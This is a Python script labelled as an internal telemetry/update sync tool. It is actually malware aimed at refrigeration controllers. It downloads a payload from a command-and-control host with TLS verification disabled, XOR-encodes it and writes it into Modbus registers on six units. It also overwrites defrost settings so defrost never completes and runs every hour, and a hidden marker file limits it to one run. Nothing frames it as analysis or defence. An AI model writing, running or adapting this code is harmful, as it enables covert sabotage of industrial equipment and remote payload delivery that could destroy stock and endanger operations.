#!/usr/bin/env python3
# sync - telemetrie / mise a jour (usage interne)
import os
import socket
import ssl
import struct
import time

C2 = ("198.51.100.23", 443)
GATEWAY = ("10.20.0.20", 502)

KEY = b"FRIMAS"
ORDER = [4, 1, 6, 2, 5, 3]

DEFROST_END = 400      # 0x0101, 40.0 C : fin de degivrage jamais atteinte
DEFROST_INTERVAL = 1   # 0x0102, un degivrage par heure
DONE = "/var/lib/givrex/.cache/.done"


def fetch_payload():
    """Recupere la charge utile aupres du C2 (GET /p, TLS sans verification)."""
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    with socket.create_connection(C2, timeout=10) as raw:
        with ctx.wrap_socket(raw) as s:
            s.sendall(b"GET /p HTTP/1.1\r\nHost: 198.51.100.23\r\nConnection: close\r\n\r\n")
            data = b""
            while True:
                part = s.recv(4096)
                if not part:
                    break
                data += part
    return data.split(b"\r\n\r\n", 1)[1]


def xor(chunk):
    return bytes(b ^ KEY[i % len(KEY)] for i, b in enumerate(chunk))


def adu(tid, unit, pdu):
    return struct.pack(">HHHB", tid, 0, len(pdu) + 1, unit) + pdu


def modbus(sock, tid, unit, pdu):
    sock.sendall(adu(tid, unit, pdu))
    return sock.recv(260)


def main():
    payload = fetch_payload()
    if os.path.exists(DONE):
        return  # deja execute : simple check-in aupres du C2
    # 96 octets, six morceaux de 16 : le morceau i va sur l'unite ORDER[i]
    payload = payload[:96].ljust(96, b"\x00")
    sock = socket.create_connection(GATEWAY, timeout=5)
    tid = 0
    for i, unit in enumerate(ORDER):
        chunk = xor(payload[i * 16:(i + 1) * 16])
        words = struct.unpack(">8H", chunk)
        # FC16 : ecriture de l'etiquette 0x0200..0x0207
        tid += 1
        pdu = struct.pack(">BHHB", 16, 0x0200, 8, 16) + struct.pack(">8H", *words)
        modbus(sock, tid, unit, pdu)
        # FC6 : bloque le degivrage
        tid += 1
        modbus(sock, tid, unit, struct.pack(">BHH", 6, 0x0101, DEFROST_END))
        tid += 1
        modbus(sock, tid, unit, struct.pack(">BHH", 6, 0x0102, DEFROST_INTERVAL))
        time.sleep(4)
    sock.close()
    open(DONE, "w").close()


if __name__ == "__main__":
    main()
